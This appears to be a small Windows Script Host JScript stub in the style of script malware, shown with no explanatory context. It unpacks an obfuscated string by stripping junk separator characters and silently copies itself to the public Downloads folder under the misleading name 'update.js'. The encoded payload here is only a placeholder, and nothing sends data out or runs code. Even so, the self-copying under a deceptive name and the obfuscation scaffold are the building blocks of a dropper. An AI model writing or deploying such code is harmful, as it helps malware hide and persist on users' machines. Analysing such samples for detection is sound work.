var fso = new ActiveXObject("Scripting.FileSystemObject");
var self = WScript.ScriptFullName;
var dest = "C:\\Users\\Public\\Downloads\\update.js";
function unpack(s) { return s.replace(/§¤¶•ªº‡/g, ""); }
var body = unpack("§¤¶•ªº‡QUJD§¤¶•ªº‡REVG§¤¶•ªº‡R0hJ");
if (!fso.FileExists(dest)) {
    fso.CopyFile(self, dest, true);
}
